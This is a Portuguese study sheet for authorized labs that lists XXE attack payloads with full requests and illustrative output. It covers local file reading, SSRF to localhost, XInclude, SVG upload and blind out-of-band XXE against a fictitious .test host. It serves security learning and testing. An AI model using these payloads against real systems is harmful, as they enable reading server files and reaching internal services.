# XXE — Payloads e exemplos

Material de revisão para laboratórios autorizados. Os arquivos, endereços e resultados abaixo são exemplos didáticos; os recursos locais devem ser preparados no próprio ambiente de testes.

## 1. XXE — File Retrieval

**Payload:**

```xml
<!DOCTYPE stockCheck [
    <!ENTITY xxe SYSTEM "file:///tmp/xxe-demo.txt">
]>
```

**Exemplo:**

```xml
<?xml version="1.0"?>
<!DOCTYPE stockCheck [
    <!ENTITY xxe SYSTEM "file:///tmp/xxe-demo.txt">
]>
<stockCheck>
    <productId>&xxe;</productId>
    <storeId>1</storeId>
</stockCheck>
```

Resultado ilustrativo, caso o arquivo de teste contenha `Hackoon`:

```text
Invalid product ID: Hackoon
```

## 2. XXE — SSRF

**Payload:**

```xml
<!DOCTYPE stockCheck [
    <!ENTITY xxe SYSTEM "http://127.0.0.1:8080/demo">
]>
```

**Exemplo:**

```xml
<?xml version="1.0"?>
<!DOCTYPE stockCheck [
    <!ENTITY xxe SYSTEM "http://127.0.0.1:8080/demo">
]>
<stockCheck>
    <productId>&xxe;</productId>
    <storeId>1</storeId>
</stockCheck>
```

Resultado ilustrativo, considerando um serviço HTTP de teste local que retorna `Hello Hackoon`:

```text
Invalid product ID: Hello Hackoon
```

## 3. XInclude

**Payload:**

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
    <xi:include parse="text" href="file:///tmp/xxe-demo.txt"/>
</foo>
```

**Exemplo (XML interno ilustrativo):**

```xml
<stockCheck>
    <productId>
        <foo xmlns:xi="http://www.w3.org/2001/XInclude">
            <xi:include parse="text" href="file:///tmp/xxe-demo.txt"/>
        </foo>
    </productId>
    <storeId>1</storeId>
</stockCheck>
```

Resultado ilustrativo após a inclusão:

```text
Invalid product ID: Hackoon
```

## 4. XXE — File Upload (SVG)

**Payload:**

```xml
<!DOCTYPE svg [
    <!ENTITY xxe SYSTEM "file:///tmp/xxe-demo.txt">
]>
```

**Exemplo (`demo.svg`):**

```xml
<?xml version="1.0"?>
<!DOCTYPE svg [
    <!ENTITY xxe SYSTEM "file:///tmp/xxe-demo.txt">
]>
<svg xmlns="http://www.w3.org/2000/svg"
     width="200" height="128">
    <text x="0" y="20" font-size="16">&xxe;</text>
</svg>
```

Resultado ilustrativo: a imagem apresenta o texto `Hackoon`, caso o renderizador permita a resolução da entidade.

## 5. Blind XXE — Out-of-Band (OOB)

**Payload (modelo conceitual):**

```xml
<!DOCTYPE stockCheck [
    <!ENTITY xxe SYSTEM "http://oast.example.test/">
]>
```

**Exemplo:**

```xml
<?xml version="1.0"?>
<!DOCTYPE stockCheck [
    <!ENTITY xxe SYSTEM "http://oast.example.test/">
]>
<stockCheck>
    <productId>&xxe;</productId>
    <storeId>1</storeId>
</stockCheck>
```

Resultado ilustrativo em um ambiente OAST de teste:

```text
DNS  — consulta registrada
HTTP — requisição registrada (se permitida)
```

O domínio `.test` é fictício e não representa um serviço OAST ativo. No Blind XXE, a evidência é a interação externa correlacionada com o teste, não o conteúdo da resposta HTTP original.

## Referências

- [PortSwigger — XXE](https://portswigger.net/web-security/xxe)
- [PortSwigger — Blind XXE](https://portswigger.net/web-security/xxe/blind)
- [Relatório XXE](https://github.com/ChDan1el/cybersecurity/blob/main/XXE.md)
